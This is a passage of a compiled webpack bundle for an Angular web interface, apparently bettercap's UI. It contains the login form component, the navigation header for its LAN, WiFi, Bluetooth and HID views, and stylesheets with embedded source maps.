(close)=\"error = submitted = false\">\r\n    {{ error.error }}\r\n  </ngb-alert>\r\n\r\n  <div class=\"form-group\">\r\n    <label for=\"username\">Username</label>\r\n    <input type=\"text\" formControlName=\"username\" id=\"username\" class=\"form-control\" autofocus>\r\n    <ngb-alert *ngIf=\"submitted && form.username.errors && form.username.errors.required\" type=\"danger\">\r\n      Username required.\r\n    </ngb-alert>\r\n  </div>\r\n  \r\n  <div class=\"form-group\">\r\n    <label for=\"password\">Password</label>\r\n    <input type=\"password\" formControlName=\"password\" id=\"password\" class=\"form-control\">\r\n    <ngb-alert *ngIf=\"submitted && form.password.errors && form.password.errors.required\" type=\"danger\">\r\n      Password required.\r\n    </ngb-alert>\r\n  </div>\r\n\r\n  <div class=\"form-group\">\r\n    <label for=\"url\">API URL</label>\r\n    <input type=\"text\" formControlName=\"url\" id=\"url\" class=\"form-control\" required>\r\n    <ngb-alert *ngIf=\"submitted && error && error.status === 0\" type=\"danger\" (close)=\"error = submitted = false\">\r\n      Can't connect to {{ api.settings.URL() }}\r\n    </ngb-alert>\r\n  </div>\r\n\r\n  <button class=\"btn btn-dark btn-lg btn-block\">Login</button>\r\n</form>\r\n"

/***/ }),

/***/ "./src/app/components/login/login.component.scss":
/*!*******************************************************!*\
  !*** ./src/app/components/login/login.component.scss ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".form-signin {\n  width: 100%;\n  max-width: 500px;\n  padding: 15px;\n  position: absolute;\n  top: 50%;\n  left: 50%;\n  -webkit-transform: translate(-50%, -50%);\n  transform: translate(-50%, -50%);\n  background-color: white;\n}\n\n.form-signin .form-control:focus {\n  z-index: 2;\n}\n\n.form-signin input[type=text] {\n  margin-bottom: -1px;\n  border-bottom-right-radius: 0;\n  border-bottom-left-radius: 0;\n}\n\n.form-signin input[type=password] {\n  margin-bottom: 10px;\n  border-top-left-radius: 0;\n  border-top-right-radius: 0;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9sb2dpbi9EOlxcYmV0dGVyY2FwXFxtb2R1bGVzXFx1aVxcd2ViLXNyYy9zcmNcXGFwcFxcY29tcG9uZW50c1xcbG9naW5cXGxvZ2luLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2xvZ2luL2xvZ2luLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0UsV0FBQTtFQUNBLGdCQUFBO0VBQ0EsYUFBQTtFQUNBLGtCQUFBO0VBQ0EsUUFBQTtFQUNBLFNBQUE7RUFDQSx3Q0FBQTtFQUNRLGdDQUFBO0VBQ1IsdUJBQUE7QUNDRjs7QURFQTtFQUNFLFVBQUE7QUNDRjs7QURFQTtFQUNFLG1CQUFBO0VBQ0EsNkJBQUE7RUFDQSw0QkFBQTtBQ0NGOztBREVBO0VBQ0UsbUJBQUE7RUFDQSx5QkFBQTtFQUNBLDBCQUFBO0FDQ0YiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL2xvZ2luL2xvZ2luLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiLmZvcm0tc2lnbmluIHtcclxuICB3aWR0aDogMTAwJTtcclxuICBtYXgtd2lkdGg6IDUwMHB4O1xyXG4gIHBhZGRpbmc6IDE1cHg7XHJcbiAgcG9zaXRpb246IGFic29sdXRlO1xyXG4gIHRvcDogNTAlO1xyXG4gIGxlZnQ6IDUwJTtcclxuICAtd2Via2l0LXRyYW5zZm9ybTogdHJhbnNsYXRlKC01MCUsIC01MCUpO1xyXG4gICAgICAgICAgdHJhbnNmb3JtOiB0cmFuc2xhdGUoLTUwJSwgLTUwJSk7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogd2hpdGU7XHJcbn1cclxuXHJcbi5mb3JtLXNpZ25pbiAuZm9ybS1jb250cm9sOmZvY3VzIHtcclxuICB6LWluZGV4OiAyO1xyXG59XHJcblxyXG4uZm9ybS1zaWduaW4gaW5wdXRbdHlwZT10ZXh0XSB7XHJcbiAgbWFyZ2luLWJvdHRvbTogLTFweDtcclxuICBib3JkZXItYm90dG9tLXJpZ2h0LXJhZGl1czogMDtcclxuICBib3JkZXItYm90dG9tLWxlZnQtcmFkaXVzOiAwO1xyXG59XHJcblxyXG4uZm9ybS1zaWduaW4gaW5wdXRbdHlwZT1wYXNzd29yZF0ge1xyXG4gIG1hcmdpbi1ib3R0b206IDEwcHg7XHJcbiAgYm9yZGVyLXRvcC1sZWZ0LXJhZGl1czogMDtcclxuICBib3JkZXItdG9wLXJpZ2h0LXJhZGl1czogMDtcclxufVxyXG4vKiMgc291cmNlTWFwcGluZ1VSTD1kYXRhOmFwcGxpY2F0aW9uL2pzb247YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk5VmMyVnljeTlsZG1sc2MyOWphMlYwTDBKaGFHRnRkWFF2VEdGaUwySmxkSFJsY21OaGNDOTFhUzl6Y21NdllYQndMMk52YlhCdmJtVnVkSE12Ykc5bmFXNHZiRzluYVc0dVkyOXRjRzl1Wlc1MExuTmpjM01pTENKemNtTXZZWEJ3TDJOdmJYQnZibVZ1ZEhNdmJHOW5hVzR2Ykc5bmFXNHVZMjl0Y0c5dVpXNTBMbk5qYzNNaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQlFVRTdSVUZEU1N4WFFVRkJPMFZCUlVFc1owSkJRVUU3UlVGRFFTeGhRVUZCTzBWQlEwRXNhMEpCUVVFN1JVRkRRU3hSUVVGQk8wVkJRMEVzVTBGQlFUdEZRVU5CTEhkRFFVRkJPMVZCUVVFc1owTkJRVUU3UlVGRFFTeDFRa0ZCUVR0QlEwRktPenRCUkZGQk8wVkJRMGtzVlVGQlFUdEJRMHhLT3p0QlJGRkJPMFZCUTBrc2JVSkJRVUU3UlVGRFFTdzJRa0ZCUVR0RlFVTkJMRFJDUVVGQk8wRkRURW83TzBGRVVVRTdSVUZEU1N4dFFrRkJRVHRGUVVOQkxIbENRVUZCTzBWQlEwRXNNRUpCUVVFN1FVTk1TaUlzSW1acGJHVWlPaUp6Y21NdllYQndMMk52YlhCdmJtVnVkSE12Ykc5bmFXNHZiRzluYVc0dVkyOXRjRzl1Wlc1MExuTmpjM01pTENKemIzVnlZMlZ6UTI5dWRHVnVkQ0k2V3lJdVptOXliUzF6YVdkdWFXNGdlMXh1SUNBZ0lIZHBaSFJvT2lBeE1EQWxPMXh1SUNBZ0lDOHZJRzFoZUMxM2FXUjBhRG9nTXpNd2NIZzdYRzRnSUNBZ2JXRjRMWGRwWkhSb09pQTFNREJ3ZUR0Y2JpQWdJQ0J3WVdSa2FXNW5PaUF4TlhCNE8xeHVJQ0FnSUhCdmMybDBhVzl1T2lCaFluTnZiSFYwWlR0Y2JpQWdJQ0IwYjNBNklEVXdKVHRjYmlBZ0lDQnNaV1owT2lBMU1DVTdYRzRnSUNBZ2RISmhibk5tYjNKdE9pQjBjbUZ1YzJ4aGRHVW9MVFV3SlN3Z0xUVXdKU2s3WEc0Z0lDQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dkMmhwZEdVN1hHNTlYRzVjYmx4dUxtWnZjbTB0YzJsbmJtbHVJQzVtYjNKdExXTnZiblJ5YjJ3Z2UxeHVYRzU5WEc1Y2JpNW1iM0p0TFhOcFoyNXBiaUF1Wm05eWJTMWpiMjUwY205c09tWnZZM1Z6SUh0Y2JpQWdJQ0I2TFdsdVpHVjRPaUF5TzF4dWZWeHVYRzR1Wm05eWJTMXphV2R1YVc0Z2FXNXdkWFJiZEhsd1pUMWNJblJsZUhSY0lsMGdlMXh1SUNBZ0lHMWhjbWRwYmkxaWIzUjBiMjA2SUMweGNIZzdYRzRnSUNBZ1ltOXlaR1Z5TFdKdmRIUnZiUzF5YVdkb2RDMXlZV1JwZFhNNklEQTdYRzRnSUNBZ1ltOXlaR1Z5TFdKdmRIUnZiUzFzWldaMExYSmhaR2wxY3pvZ01EdGNibjFjYmx4dUxtWnZjbTB0YzJsbmJtbHVJR2x1Y0hWMFczUjVjR1U5WENKd1lYTnpkMjl5WkZ3aVhTQjdYRzRnSUNBZ2JXRnlaMmx1TFdKdmRIUnZiVG9nTVRCd2VEdGNiaUFnSUNCaWIzSmtaWEl0ZEc5d0xXeGxablF0Y21Ga2FYVnpPaUF3TzF4dUlDQWdJR0p2Y21SbGNpMTBiM0F0Y21sbmFIUXRjbUZrYVhWek9pQXdPMXh1ZlZ4dUlpd2lMbVp2Y20wdGMybG5ibWx1SUh0Y2JpQWdkMmxrZEdnNklERXdNQ1U3WEc0Z0lHMWhlQzEzYVdSMGFEb2dOVEF3Y0hnN1hHNGdJSEJoWkdScGJtYzZJREUxY0hnN1hHNGdJSEJ2YzJsMGFXOXVPaUJoWW5OdmJIVjBaVHRjYmlBZ2RHOXdPaUExTUNVN1hHNGdJR3hsWm5RNklEVXdKVHRjYmlBZ2RISmhibk5tYjNKdE9pQjBjbUZ1YzJ4aGRHVW9MVFV3SlN3Z0xUVXdKU2s3WEc0Z0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklIZG9hWFJsTzF4dWZWeHVYRzR1Wm05eWJTMXphV2R1YVc0Z0xtWnZjbTB0WTI5dWRISnZiRHBtYjJOMWN5QjdYRzRnSUhvdGFXNWtaWGc2SURJN1hHNTlYRzVjYmk1bWIzSnRMWE5wWjI1cGJpQnBibkIxZEZ0MGVYQmxQWFJsZUhSZElIdGNiaUFnYldGeVoybHVMV0p2ZEhSdmJUb2dMVEZ3ZUR0Y2JpQWdZbTl5WkdWeUxXSnZkSFJ2YlMxeWFXZG9kQzF5WVdScGRYTTZJREE3WEc0Z0lHSnZjbVJsY2kxaWIzUjBiMjB0YkdWbWRDMXlZV1JwZFhNNklEQTdYRzU5WEc1Y2JpNW1iM0p0TFhOcFoyNXBiaUJwYm5CMWRGdDBlWEJsUFhCaGMzTjNiM0prWFNCN1hHNGdJRzFoY21kcGJpMWliM1IwYjIwNklERXdjSGc3WEc0Z0lHSnZjbVJsY2kxMGIzQXRiR1ZtZEMxeVlXUnBkWE02SURBN1hHNGdJR0p2Y21SbGNpMTBiM0F0Y21sbmFIUXRjbUZrYVhWek9pQXdPMXh1ZlNKZGZRPT0gKi8iLCIuZm9ybS1zaWduaW4ge1xuICB3aWR0aDogMTAwJTtcbiAgbWF4LXdpZHRoOiA1MDBweDtcbiAgcGFkZGluZzogMTVweDtcbiAgcG9zaXRpb246IGFic29sdXRlO1xuICB0b3A6IDUwJTtcbiAgbGVmdDogNTAlO1xuICAtd2Via2l0LXRyYW5zZm9ybTogdHJhbnNsYXRlKC01MCUsIC01MCUpO1xuICB0cmFuc2Zvcm06IHRyYW5zbGF0ZSgtNTAlLCAtNTAlKTtcbiAgYmFja2dyb3VuZC1jb2xvcjogd2hpdGU7XG59XG5cbi5mb3JtLXNpZ25pbiAuZm9ybS1jb250cm9sOmZvY3VzIHtcbiAgei1pbmRleDogMjtcbn1cblxuLmZvcm0tc2lnbmluIGlucHV0W3R5cGU9dGV4dF0ge1xuICBtYXJnaW4tYm90dG9tOiAtMXB4O1xuICBib3JkZXItYm90dG9tLXJpZ2h0LXJhZGl1czogMDtcbiAgYm9yZGVyLWJvdHRvbS1sZWZ0LXJhZGl1czogMDtcbn1cblxuLmZvcm0tc2lnbmluIGlucHV0W3R5cGU9cGFzc3dvcmRdIHtcbiAgbWFyZ2luLWJvdHRvbTogMTBweDtcbiAgYm9yZGVyLXRvcC1sZWZ0LXJhZGl1czogMDtcbiAgYm9yZGVyLXRvcC1yaWdodC1yYWRpdXM6IDA7XG59XG5cbiJdfQ== */"

/***/ }),

/***/ "./src/app/components/login/login.component.ts":
/*!*****************************************************!*\
  !*** ./src/app/components/login/login.component.ts ***!
  \*****************************************************/
/*! exports provided: LoginComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "LoginComponent", function() { return LoginComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _angular_forms__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! @angular/forms */ "./node_modules/@angular/forms/fesm5/forms.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _environments_environment__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../../environments/environment */ "./src/environments/environment.ts");
/* harmony import */ var url_parse__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! url-parse */ "./node_modules/url-parse/index.js");
/* harmony import */ var url_parse__WEBPACK_IMPORTED_MODULE_6___default = /*#__PURE__*/__webpack_require__.n(url_parse__WEBPACK_IMPORTED_MODULE_6__);







var LoginComponent = /** @class */ (function () {
    function LoginComponent(api, formBuilder, route, router) {
        this.api = api;
        this.formBuilder = formBuilder;
        this.route = route;
        this.router = router;
        this.submitted = false;
        this.mismatch = null;
        this.subscriptions = [];
        this.returnTo = "/";
        this.env = _environments_environment__WEBPACK_IMPORTED_MODULE_5__["environment"];
        console.log("env:", this.env);
        if (this.api.Ready()) {
            console.log("user already logged in");
            this.router.navigateByUrl("/");
        }
    }
    LoginComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.logout();
        this.returnTo = this.route.snapshot.queryParams['returnTo'] || '/';
        this.loginForm = this.formBuilder.group({
            username: [''],
            password: [''],
            url: [this.api.settings.URL(), _angular_forms__WEBPACK_IMPORTED_MODULE_3__["Validators"].required]
        });
        this.subscriptions = [
            this.api.onSessionError.subscribe(function (error) {
                console.log(error);
                _this.error = error;
                console.log("session error:" + error);
            }),
            this.api.onLoggedOut.subscribe(function (error) {
                _this.error = error;
                console.log("logged out:" + error);
            }),
            this.api.onLoggedIn.subscribe(function () {
                console.log("logged in");
                _this.router.navigateByUrl(_this.returnTo);
            })
        ];
    };
    LoginComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    Object.defineProperty(LoginComponent.prototype, "form", {
        get: function () {
            return this.loginForm.controls;
        },
        enumerable: true,
        configurable: true
    });
    LoginComponent.prototype.onSubmit = function () {
        var _this = this;
        this.error = null;
        this.submitted = true;
        if (!this.loginForm.invalid) {
            var parsed = url_parse__WEBPACK_IMPORTED_MODULE_6__(this.form.url.value, false);
            this.api.settings.schema = parsed.protocol;
            this.api.settings.host = parsed.hostname;
            this.api.settings.port = parsed.port;
            this.api.settings.path = parsed.pathname;
            this.api
                .login(this.form.username.value, this.form.password.value)
                .subscribe(function (value) { }, function (error) { _this.error = error; });
        }
    };
    LoginComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-login',
            template: __webpack_require__(/*! ./login.component.html */ "./src/app/components/login/login.component.html"),
            styles: [__webpack_require__(/*! ./login.component.scss */ "./src/app/components/login/login.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_4__["ApiService"], _angular_forms__WEBPACK_IMPORTED_MODULE_3__["FormBuilder"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["ActivatedRoute"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"]])
    ], LoginComponent);
    return LoginComponent;
}());



/***/ }),

/***/ "./src/app/components/main-header/main-header.component.html":
/*!*******************************************************************!*\
  !*** ./src/app/components/main-header/main-header.component.html ***!
  \*******************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<header id=\"uiMainHeader\" class=\"shadow-lg\">\r\n\r\n  <nav class=\"navbar navbar-dark bg-dark\">\r\n\r\n      <ul class=\"navbar-nav\">\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link\" routerLink=\"/events\">\r\n            <i class=\"fas fa-terminal\">\r\n              <span *ngIf=\"counters.events > 0\" class=\"badge badge-pill badge-danger\">{{ counters.events }}</span>\r\n            </i>\r\n            <span class=\"nav-text\">Events</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link\" [class.text-muted]=\"!api.module('net.recon').running\" routerLink=\"/lan\">\r\n            <i class=\"fa fa-network-wired\">\r\n              <span *ngIf=\"counters.hosts > 0\" class=\"badge badge-pill badge-danger\">{{ counters.hosts }}</span>\r\n            </i>\r\n            <span class=\"nav-text\">LAN</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link\" [class.text-muted]=\"!api.module('wifi').running\" routerLink=\"/wifi\">\r\n            <i class=\"fa fa-wifi\">\r\n              <span *ngIf=\"counters.aps > 0\" class=\"badge badge-pill badge-danger\">{{ counters.aps }}</span>\r\n            </i>\r\n            <span class=\"nav-text\">WiFi</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\n          <a class=\"nav-link\" [class.text-muted]=\"!api.module('ble.recon').running\" routerLink=\"/ble\">\n            <i class=\"fab fa-bluetooth-b\">\n              <span *ngIf=\"counters.ble > 0\" class=\"badge badge-pill badge-danger\">{{ counters.ble }}</span>\n            </i>\n            <span class=\"nav-text\">BLE</span>\n          </a>\n        </li>\n\n        <li class=\"nav-item\" routerLinkActive=\"active\">\n          <a class=\"nav-link\" [class.text-muted]=\"api.session && api.session.bluetooth && api.session.bluetooth.backend && !api.session.bluetooth.backend.available\" routerLink=\"/bluetooth\">\n            <i class=\"fas fa-satellite-dish\">\n              <span *ngIf=\"counters.bluetooth > 0\" class=\"badge badge-pill badge-danger\">{{ counters.bluetooth }}</span>\n            </i>\n            <span class=\"nav-text\">Bluetooth</span>\n          </a>\n        </li>\n\n        <li class=\"nav-item\" routerLinkActive=\"active\">\n          <a class=\"nav-link\" routerLink=\"/findings\">\n            <i class=\"fas fa-shield-alt\">\n              <span *ngIf=\"counters.findings > 0\" class=\"badge badge-pill badge-danger\">{{ counters.findings }}</span>\n            </i>\n            <span class=\"nav-text\">Findings</span>\n          </a>\n        </li>\n\n        <li class=\"nav-item\" routerLinkActive=\"active\">\n          <a class=\"nav-link\" [class.text-muted]=\"!api.module('hid').running\" routerLink=\"/hid\">\n            <i class=\"fa fa-keyboard\">\n              <span *ngIf=\"counters.hid > 0\" class=\"badge badge-pill badge-danger\">{{ counters.hid }}</span>\n            </i>\n            <span class=\"nav-text\">HID</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link\" [class.text-muted]=\"!api.module('gps').running\" routerLink=\"/gps\">\r\n            <i class=\"fas fa-globe-europe\">\r\n              <span *ngIf=\"counters.gps > 0\" class=\"badge badge-pill badge-danger\">\r\n                <i class=\"fas fa-satellite\"></i>\r\n                {{ counters.gps }}\r\n              </span>\r\n            </i>\r\n            <span class=\"nav-text\">Position</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link\" routerLink=\"/caplets\">\r\n            <i class=\"fas fa-scroll\">\r\n              <span *ngIf=\"counters.caplets > 0\" class=\"badge badge-pill badge-danger\">{{ counters.caplets }}</span>\r\n            </i>\r\n            <span class=\"nav-text\">Caplets</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" *ngFor=\"let mod of api.settings.pinned.modules | keyvalue\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link pinned\" \r\n             [class.text-muted]=\"!api.module(mod.key).running\"\r\n             routerLink=\"/advanced/{{ mod.key }}\" \r\n             ngbTooltip=\"{{ api.module(mod.key).description }}\" \r\n             placement=\"bottom\">\r\n            <i class=\"fa fa-{{ mod.key | modicon }}\"></i>\r\n            <span class=\"nav-text\">{{ mod.key }}</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item\" routerLinkActive=\"active\">\r\n          <a class=\"nav-link\" routerLink=\"/advanced\">\r\n            <i class=\"fa fa-cogs\">\r\n              <span *ngIf=\"counters.running > 0\" class=\"badge badge-pill badge-danger\">{{ counters.running }}</span>\r\n            </i>\r\n            <span class=\"nav-text\">Advanced</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li class=\"nav-item right\">\r\n          <a style=\"cursor:pointer\" class=\"nav-link\" (click)=\"logout()\">\r\n            <i class=\"fas fa-sign-out-alt\"></i>\r\n            <span class=\"nav-text\">Logout</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li *ngIf=\"!api.settings.omnibar\" class=\"nav-item right\">\r\n          <a class=\"nav-link\" style=\"cursor:pointer\" (click)=\"api.settings.omnibar = !api.settings.omnibar\">\r\n            <i class=\"fas fa-bars\"></i>\r\n            <span class=\"nav-text\">Omnibar</span>\r\n          </a>\r\n        </li>\r\n\r\n        <li *ngIf=\"rest.state.recording\" class=\"nav-item right replayDate\">\r\n          <span class=\"badge badge-pill badge-danger\">\r\n            <i class=\"fas fa-video\" style=\"margin-right:3px\"></i>\r\n            recording\r\n          </span>\r\n        </li>\r\n\r\n        <li *ngIf=\"rest.state.replaying\" class=\"nav-item right replayDate\">\r\n          <span class=\"badge badge-pill badge-danger\">\r\n            <i class=\"fas fa-video\" style=\"margin-right:3px\"></i>\r\n            {{ api.session.polled_at | date:'medium' }}\r\n          </span>\r\n        </li>\r\n\r\n      </ul>\r\n\r\n  </nav>\r\n\r\n  <omnibar></omnibar>\r\n</header>\r\n\r\n<div *ngIf=\"sessionError\" id=\"sessionError\">\r\n  <div class=\"alert alert-danger\" role=\"alert\">\r\n    <h5 class=\"alert-heading\">ERROR</h5>\r\n    <p class=\"mb-0\">\r\n      {{ sessionError.message }}\r\n    </p>\r\n  </div>\r\n</div>\r\n\r\n<div *ngIf=\"api.settings.Warning()\" id=\"sslWarning\">\r\n  <div class=\"alert alert-danger\" role=\"alert\">\r\n    <h5 class=\"alert-heading\">WARNING</h5>\r\n    <p class=\"mb-0\">\r\n    {{ api.settings.URL() }} is using an <strong>insecure connection</strong>, refer to <a href=\"https://www.bettercap.org/modules/core/api.rest/#parameters\" target=\"_blank\">the documentation</a> to configure the api.rest module to use SSL.<br/>\r\n    </p>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"commandError\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"commandErrorTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header error-header\">\r\n        <div class=\"modal-title error-title\" id=\"commandErrorTitle\">\r\n          <h5>Error</h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body error-body\" *ngIf=\"commandError\">\r\n        <i class=\"fas fa-exclamation-triangle\" style=\"font-size:4rem; width: 100%; text-align:center\"></i>\r\n        <br/>\r\n        <br/>\r\n        {{ commandError.error | unbash }}\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/main-header/main-header.component.scss":
/*!*******************************************************************!*\
  !*** ./src/app/components/main-header/main-header.component.scss ***!
  \*******************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "/* Colors */\n/* Fonts */\n/* Colors */\n/* Fonts */\n.mono {\n  font-family: \"Roboto Mono\", monospace;\n}\n.btn-action {\n  font-weight: 100;\n  font-size: 0.8rem;\n  white-space: nowrap;\n  padding: 0.05rem 0.3rem;\n  line-height: 1;\n  border-radius: 0.1rem;\n}\n.btn-tiny {\n  font-size: 0.7rem !important;\n}\nbutton.btn-event {\n  font-size: 0.8rem;\n  padding: 0.05rem 0.3rem;\n  line-height: 1;\n  border-radius: 0.1rem;\n}\n.navbar {\n  padding: 0.2rem 0;\n}\n@media (min-width: 768px) {\n  .navbar {\n    padding: 0.5rem 0;\n  }\n}\n.navbar .navbar-nav {\n  display: block;\n  width: 100%;\n}\n.navbar .navbar-nav li.nav-item {\n  float: left;\n  margin-left: 5px;\n}\n@media (min-width: 768px) {\n  .navbar .navbar-nav li.nav-item {\n    margin-left: 10px;\n  }\n}\n.navbar .navbar-nav li.nav-item:first {\n  margin-left: 0px;\n}\n.navbar .navbar-nav li.right {\n  float: right;\n  margin-left: 0;\n  margin-right: 10px;\n}\n.navbar .navbar-nav .nav-link {\n  text-align: center;\n  display: table-cell;\n  vertical-align: middle;\n  padding-top: 0;\n  padding-bottom: 0;\n  height: 50px;\n}\n@media (min-width: 768px) {\n  .navbar .navbar-nav .nav-link {\n    height: 70px;\n  }\n}\n.navbar .navbar-nav .nav-link .nav-text {\n  display: none;\n}\n@media (min-width: 768px) {\n  .navbar .navbar-nav .nav-link .nav-text {\n    display: inline;\n  }\n}\n.navbar .navbar-nav .nav-link > *[class^=fa] {\n  display: block;\n  position: relative;\n  width: 48px;\n  font-size: 24px;\n  top: 0;\n  margin: 2px auto 4px auto;\n  line-height: 24px;\n}\n.navbar .navbar-nav .nav-link > *[class^=fa] .badge {\n  font-size: 0.75rem;\n  position: absolute;\n  right: 0;\n  top: -7px;\n  font-family: sans-serif;\n}\n#sessionError {\n  padding: 5px;\n  background-color: #343a40;\n}\ndiv.error-header {\n  background-color: #d2322d;\n  color: white;\n  border-bottom: 1px solid #c2221d;\n}\ndiv.error-body {\n  text-align: center;\n}\n.toast-bootstrap-compatibility-fix {\n  opacity: 1;\n}\ndiv.toast-message {\n  font-size: 10rem !important;\n}\n.navbar-dark .navbar-nav .active > .nav-link, .navbar-dark .navbar-nav .nav-link.active, .navbar-dark .navbar-nav .nav-link.show, .navbar-dark .navbar-nav .show > .nav-link {\n  text-shadow: 0 2px 5px rgba(0, 0, 0, 0.26), 0 2px 5px rgba(0, 0, 0, 0.33);\n}\nli.replayDate {\n  padding-top: 40px;\n  font-size: 0.8rem;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9tYWluLWhlYWRlci9EOlxcYmV0dGVyY2FwXFxtb2R1bGVzXFx1aVxcd2ViLXNyYy9zcmNcXGFwcFxcY29tcG9uZW50c1xcbWFpbi1oZWFkZXJcXG1haW4taGVhZGVyLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL21haW4taGVhZGVyL21haW4taGVhZGVyLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBLFdBQUE7QUFDQSxVQUFBO0FBQ0EsV0FBQTtBQUNBLFVBQUE7QUFDQTtFQUNFLHFDQUFBO0FDQ0Y7QURDQTtFQUNFLGdCQUFBO0VBQ0EsaUJBQUE7RUFDQSxtQkFBQTtFQUNBLHVCQUFBO0VBQ0EsY0FBQTtFQUNBLHFCQUFBO0FDRUY7QURBQTtFQUNFLDRCQUFBO0FDR0Y7QUREQTtFQUNFLGlCQUFBO0VBQ0EsdUJBQUE7RUFDQSxjQUFBO0VBQ0EscUJBQUE7QUNJRjtBREZBO0VBQ0UsaUJBQUE7QUNLRjtBREhBO0VBQ0U7SUFDRSxpQkFBQTtFQ01GO0FBQ0Y7QURKQTtFQUNFLGNBQUE7RUFDQSxXQUFBO0FDTUY7QURKQTtFQUNFLFdBQUE7RUFDQSxnQkFBQTtBQ09GO0FETEE7RUFDRTtJQUNFLGlCQUFBO0VDUUY7QUFDRjtBRE5BO0VBQ0UsZ0JBQUE7QUNRRjtBRE5BO0VBQ0UsWUFBQTtFQUNBLGNBQUE7RUFDQSxrQkFBQTtBQ1NGO0FEUEE7RUFDRSxrQkFBQTtFQUNBLG1CQUFBO0VBQ0Esc0JBQUE7RUFDQSxjQUFBO0VBQ0EsaUJBQUE7RUFDQSxZQUFBO0FDVUY7QURSQTtFQUNFO0lBQ0UsWUFBQTtFQ1dGO0FBQ0Y7QURUQTtFQUNFLGFBQUE7QUNXRjtBRFRBO0VBQ0U7SUFDRSxlQUFBO0VDWUY7QUFDRjtBRFZBO0VBQ0UsY0FBQTtFQUNBLGtCQUFBO0VBQ0EsV0FBQTtFQUNBLGVBQUE7RUFDQSxNQUFBO0VBQ0EseUJBQUE7RUFDQSxpQkFBQTtBQ1lGO0FEVkE7RUFDRSxrQkFBQTtFQUNBLGtCQUFBO0VBQ0EsUUFBQTtFQUNBLFNBQUE7RUFDQSx1QkFBQTtBQ2FGO0FEWEE7RUFDRSxZQUFBO0VBQ0EseUJBQUE7QUNjRjtBRFpBO0VBQ0UseUJBQUE7RUFDQSxZQUFBO0VBQ0EsZ0NBQUE7QUNlRjtBRGJBO0VBQ0Usa0JBQUE7QUNnQkY7QURkQTtFQUNFLFVBQUE7QUNpQkY7QURmQ